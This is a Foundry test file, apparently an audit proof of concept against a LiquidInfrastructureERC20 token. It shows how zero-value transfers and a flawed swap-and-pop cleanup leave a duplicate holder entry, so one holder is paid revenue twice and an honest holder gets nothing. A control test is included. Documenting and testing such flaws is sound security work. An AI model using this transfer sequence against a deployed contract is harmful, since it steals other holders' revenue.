// SPDX-License-Identifier: Apache-2.0
pragma solidity 0.8.12;

import "forge-std/Test.sol";
import "contracts/LiquidInfrastructureERC20.sol";

/// @notice An EIP-20 style revenue token that reports a failed transfer by
/// returning false, as the standard permits, so an unpaid duplicate
/// entitlement is observable instead of reverting the epoch.
contract RevenueToken {
    mapping(address => uint256) public balanceOf;
    uint256 public totalSupply;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
        totalSupply += amount;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        require(to != address(0), "transfer to zero");
        if (balanceOf[msg.sender] < amount) {
            return false;
        }
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

contract H1AsymmetryL10Test is Test {
    RevenueToken internal revenue;
    LiquidInfrastructureERC20 internal erc;

    address internal alice = makeAddr("alice");
    address internal bob = makeAddr("bob");
    address internal carol = makeAddr("carol");

    uint256 internal constant PERIOD = 5;

    function setUp() public {
        revenue = new RevenueToken();

        address[] memory managed = new address[](0);
        address[] memory approved = new address[](3);
        approved[0] = alice;
        approved[1] = bob;
        approved[2] = carol;
        address[] memory distributable = new address[](1);
        distributable[0] = address(revenue);

        erc = new LiquidInfrastructureERC20(
            "Liquid Infrastructure",
            "LIQ",
            managed,
            approved,
            PERIOD,
            distributable
        );
    }

    function _distributeAll() internal {
        vm.roll(erc.LastDistribution() + PERIOD);
        erc.distributeToAllHolders();
    }

    function test_H1AsymmetryL10_StaleDuplicateSurvivesExitAndStealsRevenue() public {
        erc.mint(alice, 100);
        erc.mint(bob, 200);

        // Alice exits, then two zero-value receipts register duplicate entries
        // while her balance is zero. A nonzero receipt appends one more entry.
        vm.prank(alice);
        erc.transfer(bob, 100);
        vm.prank(bob);
        erc.transfer(alice, 0);
        vm.prank(bob);
        erc.transfer(alice, 0);
        vm.prank(bob);
        erc.transfer(alice, 100);

        // Her full exit runs the swap-and-pop cleanup. Each matched index is
        // replaced by the tail duplicate, then i advances past it, so one
        // zero-balance entry survives.
        vm.prank(alice);
        erc.transfer(bob, 100);
        assertEq(erc.balanceOf(alice), 0, "alice exited");

        // Re-entry sees a zero pre-transfer balance and appends another entry
        // for the same 100 shares. Carol then joins as an honest holder.
        vm.prank(bob);
        erc.transfer(alice, 100);
        vm.prank(bob);
        erc.transfer(carol, 100);
        assertEq(erc.balanceOf(alice), 100, "alice holds 100 shares");
        assertEq(erc.balanceOf(carol), 100, "carol holds 100 shares");
        assertEq(erc.totalSupply(), 300, "300 shares outstanding");

        // One epoch with 300 revenue units and 300 shares: entitlement is 1
        // per share. The registry has one entry for carol but two for alice.
        revenue.mint(address(erc), 300);
        _distributeAll();

        assertEq(
            revenue.balanceOf(alice),
            200,
            "stale duplicate entry is paid twice for one 100-share balance"
        );
        assertEq(
            revenue.balanceOf(carol),
            0,
            "honest holder's 100-unit entitlement is consumed by the duplicate"
        );
    }

    function test_H1AsymmetryL10_Control_SingleEntryPaidOnce() public {
        erc.mint(alice, 100);
        erc.mint(bob, 200);

        // Without duplicate registration a full exit removes alice's only
        // entry, and re-entry creates exactly one new entry.
        vm.prank(alice);
        erc.transfer(bob, 100);
        vm.prank(bob);
        erc.transfer(alice, 100);
        vm.prank(bob);
        erc.transfer(carol, 100);
        assertEq(erc.balanceOf(alice), 100, "alice holds 100 shares");
        assertEq(erc.balanceOf(carol), 100, "carol holds 100 shares");
        assertEq(erc.totalSupply(), 300, "300 shares outstanding");

        revenue.mint(address(erc), 300);
        _distributeAll();

        assertEq(revenue.balanceOf(alice), 100, "alice is paid once");
        assertEq(revenue.balanceOf(carol), 100, "carol is paid once");
    }
}